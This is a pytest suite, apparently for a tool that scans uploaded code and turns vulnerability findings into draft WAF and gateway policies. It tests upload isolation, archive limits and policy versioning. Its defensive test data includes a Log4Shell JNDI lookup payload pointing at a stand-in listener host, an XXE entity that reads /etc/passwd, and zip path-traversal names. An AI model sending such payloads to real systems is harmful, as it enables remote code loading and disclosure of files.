"""Exercise upload isolation and draft-policy versioning without a native scanner."""

import io
import json
import stat
import sys
import types
import zipfile
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from app.core import code_workflow as workflow
from app.core.auth import create_user
from app.main import app


def _archive(entries):
    stream = io.BytesIO()
    with zipfile.ZipFile(stream, "w", zipfile.ZIP_DEFLATED) as archive:
        for name, content in entries:
            archive.writestr(name, content)
    return stream.getvalue()


def _docx(paragraphs):
    namespace = "http://schemas.openxmlformats.org/wordprocessingml/2006/main"
    body = "".join(f"<w:p><w:r><w:t>{text}</w:t></w:r></w:p>" for text in paragraphs)
    document = f'<?xml version="1.0" encoding="UTF-8"?><w:document xmlns:w="{namespace}"><w:body>{body}</w:body></w:document>'
    return _archive([("word/document.xml", document)])


@pytest.fixture
def source_client(monkeypatch, tmp_path):
    """Keep metadata isolated and prove that only the scanner reads source."""
    monkeypatch.setenv("POLICY_GUARD_DATA_DIR", str(tmp_path / "state"))
    observed = {"folders": [], "contents": [], "descriptions": [], "route": "/users/<user_id>", "raise": False,
                "extra_findings": []}
    scanner = types.ModuleType("app.scanning")

    class ScannerError(Exception):
        code = "TEST_SCANNER_FAILURE"

    def scan_directory(folder, description=None):
        observed["folders"].append(folder)
        observed["contents"].extend(path.read_text() for path in folder.rglob("*.py"))
        observed["descriptions"].append(description)
        if observed["raise"]:
            raise ScannerError("test scanner is unavailable")
        findings = [{
            "rule_id": "test.sql-concatenation", "file": "app.py", "line": 3,
            "language": "python", "vuln_type": "sql_injection", "severity": "high",
            "confidence": "medium", "message": "Review concatenated SQL",
            "route": observed["route"], "method": "GET", "status": "confirmed",
            "description_hint": True,
        }]
        findings.extend(observed["extra_findings"])
        return {"engine": "test-stub", "findings": findings, "warnings": []}

    scanner.ScannerError = ScannerError
    scanner.scan_directory = scan_directory
    monkeypatch.setitem(sys.modules, "app.scanning", scanner)
    create_user("admin", "Test-Admin-Password-2026", "admin")
    with TestClient(app) as client:
        response = client.post("/api/v1/auth/login", json={
            "username": "admin", "password": "Test-Admin-Password-2026",
        })
        assert response.status_code == 200
        client.headers["X-CSRF-Token"] = response.json()["user"]["csrf_token"]
        yield client, observed


def _upload(client, source=b"print('source is only data')", target="https://service.internal", description=None):
    files = {"file": ("app.py", source, "text/plain")}
    files["description_file"] = description or ("notes.md", "app.py:1 SQL注入".encode(), "text/markdown")
    return client.post("/api/v1/code/scan", data={
        "project_name": "orders", "target_base_url": target, "auto_generate": "false",
    }, files=files)


def test_c_source_is_accepted_without_execution(tmp_path):
    destination = tmp_path / "upload"
    destination.mkdir()
    assert workflow.unpack_sources(b"int main(void) { return 0; }\n", "main.c", destination) == 1
    assert (destination / "main.c").read_text(encoding="utf-8") == "int main(void) { return 0; }\n"


def _confirmed_vuln():
    return {
        "vuln_id": "CVE-2021-44228",
        "vuln_type": "rce",
        "cwe": "CWE-502",
        "title": "Log4j 2.14.1 JNDI 查找注入",
        "severity": "critical",
        "target": {"scheme": "http", "host": "127.0.0.1", "port": 8083},
        "poc": {
            "method": "GET",
            "uri": "http://127.0.0.1:8083/?input=probe",
            "headers": {"Host": "127.0.0.1:8083"},
            "query": {"input": "${jndi:ldap://log4shell-listener:1389/PolicyGuardProbe}"},
        },
    }


@pytest.mark.parametrize("name", ["../escape.py", "/absolute.py", "C:\\temp\\escape.py", "nested\\..\\escape.py"])
def test_zip_traversal_is_rejected(tmp_path, name):
    destination = tmp_path / "upload"
    destination.mkdir()
    with pytest.raises(ValueError, match="不安全"):
        workflow.unpack_sources(_archive([(name, "bad")]), "source.zip", destination)
    assert not list(destination.rglob("*.py"))
    assert not (tmp_path / "escape.py").exists()


def test_zip_symlink_is_rejected(tmp_path):
    link = zipfile.ZipInfo("link.py")
    link.create_system = 3
    link.external_attr = (stat.S_IFLNK | 0o777) << 16
    with pytest.raises(ValueError, match="符号链接"):
        workflow.unpack_sources(_archive([(link, "../outside.py")]), "source.zip", tmp_path)


def test_archive_limits_are_enforced_before_scanning(monkeypatch, tmp_path):
    content = _archive([("first.py", "123456789"), ("second.py", "a")])
    monkeypatch.setattr(workflow, "MAX_UPLOAD", len(content) - 1)
    with pytest.raises(ValueError, match="上传文件"):
        workflow.unpack_sources(content, "source.zip", tmp_path)
    monkeypatch.setattr(workflow, "MAX_UPLOAD", 1024 * 1024)
    monkeypatch.setattr(workflow, "MAX_UNPACKED", 5)
    with pytest.raises(ValueError, match="解压大小"):
        workflow.unpack_sources(content, "source.zip", tmp_path)
    monkeypatch.setattr(workflow, "MAX_UNPACKED", 100)
    monkeypatch.setattr(workflow, "MAX_FILE", 5)
    with pytest.raises(ValueError, match="源文件超过"):
        workflow.unpack_sources(content, "source.zip", tmp_path)


def test_archive_rejects_case_collisions(tmp_path):
    with pytest.raises(ValueError, match="大小写冲突"):
        workflow.unpack_sources(_archive([("App.py", "a"), ("app.py", "b")]), "source.zip", tmp_path)


@pytest.mark.parametrize("target", [
    "https://user:password@example.com", "https://example.com/api", "https://example.com?key=x",
    "https://example.com#fragment", "ftp://example.com", "https://example.com:99999",
])
def test_target_rejects_credentials_and_non_origin_values(target):
    with pytest.raises(ValueError):
        workflow.normalize_target(target)


@pytest.mark.parametrize("filename", ["notes.txt", "notes.md"])
def test_text_description_is_parsed_as_utf8(filename):
    result = workflow.parse_description("\ufeffapp.py:11 命令执行\n\n第二行\n".encode(), filename)
    assert result["filename"] == filename
    assert result["format"] == filename.rsplit(".", 1)[1]
    assert result["text"] == "app.py:11 命令执行\n第二行"
    assert result["character_count"] == len(result["text"])


def test_docx_description_extracts_only_document_text():
    result = workflow.parse_description(_docx(["app.py:11 命令执行", "app.py:20 SQL注入"]), "notes.docx")
    assert result["format"] == "docx"
    assert result["text"] == "app.py:11 命令执行\napp.py:20 SQL注入"


@pytest.mark.parametrize("content,filename,message", [
    (b"", "notes.txt", "为空"),
    (b"content", "notes.pdf", "仅支持"),
    (b"\xff", "notes.txt", "UTF-8"),
    (b"not a docx", "notes.docx", "有效的 DOCX"),
    (b" \n", "notes.md", "可读取文本"),
])
def test_invalid_descriptions_are_rejected(content, filename, message):
    with pytest.raises(ValueError, match=message):
        workflow.parse_description(content, filename)


def test_description_content_limits_are_enforced(monkeypatch):
    monkeypatch.setattr(workflow, "MAX_DESCRIPTION", 3)
    with pytest.raises(ValueError, match="超过 2 MiB"):
        workflow.parse_description(b"1234", "notes.txt")
    monkeypatch.setattr(workflow, "MAX_DESCRIPTION", 1024)
    monkeypatch.setattr(workflow, "MAX_DESCRIPTION_CHARS", 3)
    with pytest.raises(ValueError, match="200000"):
        workflow.parse_description(b"1234", "notes.txt")


def test_docx_declarations_are_rejected():
    content = _archive([("word/document.xml", "<!DOCTYPE doc [<!ENTITY xxe SYSTEM 'file:///etc/passwd'>]><doc/>")])
    with pytest.raises(ValueError, match="不支持的声明"):
        workflow.parse_description(content, "notes.docx")


def test_upload_reads_source_without_executing_it_and_removes_temp_files(source_client, tmp_path):
    client, observed = source_client
    marker = tmp_path / "executed.txt"
    source = f"from pathlib import Path\nPath({str(marker)!r}).write_text('executed')\n".encode()
    response = _upload(client, source)
    assert response.status_code == 200
    body = response.json()
    assert body["findings"][0]["status"] == "candidate"
    assert body["uploaded_source_files"] == 1
    assert body["description_document"]["locations"][0]["file"] == "app.py"
    assert observed["contents"] == [source.decode()]
    assert observed["descriptions"][0]["filename"] == "notes.md"
    assert not marker.exists()
    assert observed["folders"] and all(not folder.exists() for folder in observed["folders"])
    assert not list((tmp_path / "state").rglob("*.py"))


def test_optional_description_reaches_scanner_without_becoming_source(source_client, tmp_path):
    client, observed = source_client
    response = _upload(client, description=("notes.md", "# 线索\napp.py:1 SQL注入\n".encode(), "text/markdown"))
    assert response.status_code == 200
    body = response.json()
    assert observed["descriptions"][0]["filename"] == "notes.md"
    assert observed["descriptions"][0]["text"] == "# 线索\napp.py:1 SQL注入"
    assert body["description_document"]["format"] == "md"
    assert body["description_document"]["text"].endswith("app.py:1 SQL注入")
    assert observed["contents"] == ["print('source is only data')"]
    assert not list((tmp_path / "state").rglob("*.md"))
    stored = json.loads(next((tmp_path / "state" / "scans").glob("*.json")).read_text(encoding="utf-8"))
    assert "text" not in stored["description_document"]
    assert all(not folder.exists() for folder in observed["folders"])


def test_description_list_scope_ignores_other_findings(source_client, tmp_path):
    client, observed = source_client
    observed["extra_findings"] = [{
        "rule_id": "test.xss", "file": "app.py", "line": 9, "language": "python",
        "vuln_type": "xss", "severity": "high", "confidence": "medium",
        "message": "未列入代码说明的其它漏洞发现", "route": "/other", "method": "GET",
        "status": "candidate",
    }]
    response = client.post("/api/v1/code/scan", data={
        "project_name": "scoped", "target_base_url": "https://service.internal",
    }, files={
        "file": ("app.py", b"print(1)"),
        "description_file": ("notes.md", "app.py:1 SQL注入".encode()),
    })
    assert response.status_code == 200, response.text
    body = response.json()
    assert [item["vuln_type"] for item in body["findings"]] == ["sql_injection"]
    assert body["analysis_scope"] == {"mode": "description-list", "listed": 1, "kept": 1, "excluded": 1}
    assert any("限定分析范围" in warning and "已忽略" in warning for warning in body["warnings"])
    generation = body["generation"]
    assert generation["findings_count"] == 1
    assert [item["finding_id"] for item in generation["policies"]] == [body["findings"][0]["finding_id"]]
    stored = json.loads(next((tmp_path / "state" / "scans").glob("*.json")).read_text(encoding="utf-8"))
    assert stored["analysis_scope"] == {"mode": "description-list", "listed": 1, "kept": 1, "excluded": 1}
    assert [item["vuln_type"] for item in stored["findings"]] == ["sql_injection"]
    assert client.get(f"/api/v1/code/projects/{body['project_id']}/revisions").json()["revisions"]


def test_save_scan_without_description_keeps_all_findings(tmp_path, monkeypatch):
    monkeypatch.setenv("POLICY_GUARD_DATA_DIR", str(tmp_path))
    from app.core import code_workflow as workflow

    scan = {"warnings": [], "findings": [
        {"rule_id": "r1", "file": "app.py", "line": 2, "vuln_type": "sql_injection"},
        {"rule_id": "r2", "file": "run.py", "line": 6, "vuln_type": "rce"},
    ]}
    saved = workflow.save_scan("input-list", "https://service.internal", scan)
    assert [item["vuln_type"] for item in saved["findings"]] == ["sql_injection", "rce"]
    assert saved["analysis_scope"] == {"mode": "input-list", "kept": 2, "excluded": 0}
    assert all("description_hint" not in item for item in saved["findings"])


def test_scan_failure_also_removes_uploaded_source(source_client):
    client, observed = source_client
    observed["raise"] = True
    response = _upload(client)
    assert response.status_code == 503
    assert response.json()["detail"]["code"] == "TEST_SCANNER_FAILURE"
    assert observed["folders"] and all(not folder.exists() for folder in observed["folders"])


def test_findings_without_route_cannot_generate_a_draft(source_client):
    client, observed = source_client
    observed["route"] = None
    scan = _upload(client).json()
    response = client.post("/api/v1/code/patches", json={
        "scan_id": scan["scan_id"], "selected_finding_ids": [scan["findings"][0]["finding_id"]],
    })
    assert response.status_code == 200
    item = response.json()["policies"][0]
    assert item["generation_status"] == "template"
    assert "target_path" in item["missing_fields"]
    history = client.get(f"/api/v1/code/projects/{scan['project_id']}/revisions")
    assert history.status_code == 200 and len(history.json()["revisions"]) == 1


def test_patch_versions_preserve_old_download_and_reject_stale_updates(source_client):
    client, _ = source_client
    scan = _upload(client).json()
    finding = scan["findings"][0]
    body = {"scan_id": scan["scan_id"], "selected_finding_ids": [finding["finding_id"]]}
    first_response = client.post("/api/v1/code/patches", json=body)
    assert first_response.status_code == 200
    first = first_response.json()
    assert first["revision"].startswith("r0001-")
    assert first["draft"] is True
    assert first["policies"][0]["vulnerability_status"] == "candidate"
    assert first["policies"][0]["validation_scope"] == "structure_and_conflicts_only_no_poc"
    first_download = client.get(first["download_url"])
    assert first_download.status_code == 200
    with zipfile.ZipFile(io.BytesIO(first_download.content)) as archive:
        assert {"配置包清单.json", "防护策略.json", "waf/modsecurity.conf", "gateway/apisix.json"}.issubset(archive.namelist())
        manifest = json.loads(archive.read("配置包清单.json"))
        assert manifest["draft"] is True
        assert not any(name.endswith(".py") for name in archive.namelist())

    second_response = client.post("/api/v1/code/patches", json={**body, "existing_revision": first["revision"]})
    assert second_response.status_code == 200
    second = second_response.json()
    assert second["revision"].startswith("r0002-")
    assert second["replaces_revision"] == first["revision"]
    assert client.get(first["download_url"]).content == first_download.content
    stale = client.post("/api/v1/code/patches", json={**body, "existing_revision": first["revision"]})
    assert stale.status_code == 409
    history_response = client.get(f"/api/v1/code/projects/{scan['project_id']}/revisions").json()
    history = history_response["revisions"]
    assert [item["revision"] for item in history] == [second["revision"], first["revision"]]
    records = history_response["records"]
    assert len(records) == 2
    current = next(item for item in records if item["revision"] == second["revision"])
    previous = next(item for item in records if item["revision"] == first["revision"])
    assert current["vuln_type"] == "sql_injection"
    assert current["target_path"] == "/users/<user_id>"
    assert current["strategy_types"] == ["block_uri", "rasp_hook"]
    assert current["products"] == ["api_gateway", "rasp", "waf"]
    assert current["status"] == "pending_verification"
    assert previous["status"] == "superseded"
    assert current["expires_at"] > current["created_at"]


def test_invalid_finding_selection_is_rejected(source_client):
    client, _ = source_client
    scan = _upload(client).json()
    response = client.post("/api/v1/code/patches", json={
        "scan_id": scan["scan_id"], "selected_finding_ids": ["not-in-this-scan"],
    })
    assert response.status_code == 422


def test_confirmed_json_generates_precise_policy_without_source_scanner(source_client):
    client, observed = source_client
    response = client.post("/api/v1/code/scan", data={"project_name": "", "target_base_url": "", "auto_generate": "false"}, files={
        "file": ("log4shell.json", json.dumps(_confirmed_vuln()).encode(), "application/json"),
    })
    assert response.status_code == 200
    scan = response.json()
    assert scan["input_type"] == "vulnerability_json"
    assert scan["project_name"] == "CVE-2021-44228"
    assert scan["target_base_url"] == "http://127.0.0.1:8083"
    assert scan["findings"][0]["status"] == "confirmed"
    assert scan["findings"][0]["route"] == "/"
    assert observed["folders"] == []

    finding = scan["findings"][0]
    patch_response = client.post("/api/v1/code/patches", json={
        "scan_id": scan["scan_id"], "selected_finding_ids": [finding["finding_id"]],
    })
    assert patch_response.status_code == 200
    patch = patch_response.json()
    item = patch["policies"][0]
    assert item["vulnerability_status"] == "confirmed"
    assert item["validation_scope"] == "structure_and_conflicts_only_dynamic_validation_required"
    assert item["validation"]["integrity_passed"] is True
    assert item["validation"]["conflict_free"] is True
    assert not any(rule["type"] == "block_uri" for rule in item["policy"]["rules"])
    condition = next(c for rule in item['policy']['rules'] for c in rule['conditions'] if c['field'] == 'param:input')
    assert condition["field"] == "param:input"
    assert "SecRule ARGS:input" in item["rendered"]["modsecurity"]

    download = client.get(patch["download_url"])
    assert download.status_code == 200
    with zipfile.ZipFile(io.BytesIO(download.content)) as archive:
        assert "SecRule ARGS:input" in archive.read("waf/modsecurity.conf").decode()
    history = client.get(f"/api/v1/code/projects/{scan['project_id']}/revisions").json()
    assert history["records"][0]["vulnerability_status"] == "confirmed"


def test_json_input_accepts_generate_request_wrapper(source_client):
    client, _ = source_client
    response = client.post("/api/v1/code/scan", data={"auto_generate": "false"}, files={
        "file": ("wrapped.json", json.dumps({"vuln": _confirmed_vuln(), "targets": ["all"]}).encode(), "application/json"),
    })
    assert response.status_code == 200
    assert response.json()["vuln"]["vuln_id"] == "CVE-2021-44228"


@pytest.mark.parametrize("content,message", [
    (b"not-json", "有效 JSON"),
    (b"[]", "漏洞对象"),
    (b'{"vuln_id":"missing-fields"}', "字段不完整"),
])
def test_invalid_json_inputs_are_rejected(source_client, content, message):
    client, observed = source_client
    response = client.post("/api/v1/code/scan", data={"auto_generate": "false"}, files={
        "file": ("invalid.json", content, "application/json"),
    })
    assert response.status_code == 422
    assert message in response.json()["detail"]
    assert observed["folders"] == []


def test_json_target_override_rebinds_record(source_client):
    client, _ = source_client
    response = client.post("/api/v1/code/scan", data={"target_base_url": "http://127.0.0.1:9999"}, files={
        "file": ("log4shell.json", json.dumps(_confirmed_vuln()).encode(), "application/json"),
    })
    assert response.status_code == 200
    assert response.json()["findings"][0]["vuln"]["target"]["port"] == 9999


def test_visual_report_endpoints_serve_html_and_legacy_fallback(source_client, tmp_path):
    client, _ = source_client
    scan = _upload(client).json()
    finding = scan["findings"][0]
    patch_response = client.post("/api/v1/code/patches", json={
        "scan_id": scan["scan_id"], "selected_finding_ids": [finding["finding_id"]],
    })
    assert patch_response.status_code == 200
    patch = patch_response.json()
    item = patch["policies"][0]
    base = f"/api/v1/code/projects/{scan['project_id']}/revisions/{patch['revision']}"
    assert patch["visual_report_url"] == base + "/visual-report"
    assert item["visual_report_url"] == base + f"/findings/{finding['finding_id']}/visual-report"

    revision_html = client.get(patch["visual_report_url"])
    assert revision_html.status_code == 200
    assert revision_html.headers["content-type"] == "text/html; charset=utf-8"
    disposition = revision_html.headers["content-disposition"]
    assert disposition.startswith('inline; filename="visual-report.html"')
    assert "filename*=UTF-8''%E9%98%B2%E6%8A%A4%E6%8A%A5%E5%91%8A.html" in disposition
    assert revision_html.text.startswith("<!doctype html>")
    assert "防护分析报告" in revision_html.text
    assert "综合分析结果" in revision_html.text
    assert "防护策略（Policy IR）" in revision_html.text

    finding_html = client.get(item["visual_report_url"])
    assert finding_html.status_code == 200
    assert finding_html.headers["content-type"] == "text/html; charset=utf-8"
    assert "源码节选" in finding_html.text
    assert "问题位置" in finding_html.text

    folder = tmp_path / "state" / "projects" / scan["project_id"]
    revision_file = folder / f"{patch['revision']}.html"
    finding_file = folder / patch["revision"] / f"{finding['finding_id']}.html"
    assert revision_file.is_file() and finding_file.is_file()
    revision_file.unlink()
    finding_file.unlink()
    legacy_revision = client.get(patch["visual_report_url"])
    assert legacy_revision.status_code == 200
    assert legacy_revision.text.startswith("<!doctype html>")
    assert "防护策略（Policy IR）" in legacy_revision.text
    legacy_finding = client.get(item["visual_report_url"])
    assert legacy_finding.status_code == 200
    assert "源码节选" in legacy_finding.text

    missing = client.get(base + "/findings/" + "x" * 20 + "/visual-report")
    assert missing.status_code == 404
    invalid = client.get(base + "/findings/bad.id/visual-report")
    assert invalid.status_code == 422
    other = client.get(base + "/findings/" + finding["finding_id"] + "/other")
    assert other.status_code == 404
    pending = client.get(f"/api/v1/code/projects/{scan['project_id']}/revisions/r0009-deadbeef/visual-report")
    assert pending.status_code == 404


def test_upload_limits_default_to_512_mib_and_env_override():
    import os
    import subprocess

    root = Path(__file__).resolve().parents[1]
    env = {key: value for key, value in os.environ.items()
           if key not in {"POLICY_GUARD_MAX_UPLOAD_BYTES", "POLICY_GUARD_MAX_UNPACKED_BYTES"}}
    script = "from app.core import code_workflow as w; print(w.MAX_UPLOAD, w.MAX_UNPACKED)"
    done = subprocess.run([sys.executable, "-c", script], cwd=root, env=env,
                          capture_output=True, text=True)
    assert done.returncode == 0, done.stderr
    assert done.stdout.split() == [str(512 * 1024 * 1024), str(2048 * 1024 * 1024)]
    env["POLICY_GUARD_MAX_UPLOAD_BYTES"] = str(64 * 1024 * 1024)
    done = subprocess.run([sys.executable, "-c", script], cwd=root, env=env,
                          capture_output=True, text=True)
    assert done.returncode == 0, done.stderr
    assert done.stdout.split() == [str(64 * 1024 * 1024), str(2048 * 1024 * 1024)]
    env["POLICY_GUARD_MAX_UPLOAD_BYTES"] = str(1536)
    done = subprocess.run([sys.executable, "-c", script], cwd=root, env=env,
                          capture_output=True, text=True)
    assert done.returncode == 0, done.stderr
    assert done.stdout.split()[0] == "1536"


def test_unpack_sources_accepts_path_and_enforces_member_limit(monkeypatch, tmp_path):
    archive_path = tmp_path / "source.zip"
    archive_path.write_bytes(_archive([("a.py", "print(1)\n"), ("sub/b.py", "print(2)\n")]))
    out = tmp_path / "out"
    out.mkdir()
    assert workflow.unpack_sources(archive_path, "source.zip", out) == 2
    assert (out / "a.py").read_text(encoding="utf-8") == "print(1)\n"
    assert (out / "sub" / "b.py").read_text(encoding="utf-8") == "print(2)\n"
    single = tmp_path / "solo.py"
    single.write_text("x = 1\n", encoding="utf-8")
    out2 = tmp_path / "out2"
    out2.mkdir()
    assert workflow.unpack_sources(single, "solo.py", out2) == 1
    assert (out2 / "solo.py").read_text(encoding="utf-8") == "x = 1\n"
    monkeypatch.setattr(workflow, "MAX_ARCHIVE_MEMBERS", 1)
    out3 = tmp_path / "out3"
    out3.mkdir()
    with pytest.raises(ValueError, match="条目数"):
        workflow.unpack_sources(archive_path, "source.zip", out3)


def test_scan_endpoint_streams_upload_and_enforces_total_budget(source_client, monkeypatch):
    from app.api import routes_code

    client, observed = source_client
    monkeypatch.setattr(routes_code, "MAX_UPLOAD", 32)
    response = client.post("/api/v1/code/scan", data={
        "project_name": "orders", "target_base_url": "https://service.internal", "auto_generate": "false",
    }, files={
        "file": ("app.py", b"print('a long source line for budget')\n" * 4, "text/plain"),
        "description_file": ("notes.md", "app.py:1 SQL注入".encode(), "text/markdown"),
    })
    assert response.status_code == 422
    assert "总大小超过允许上限" in response.text
    assert observed["folders"] == []
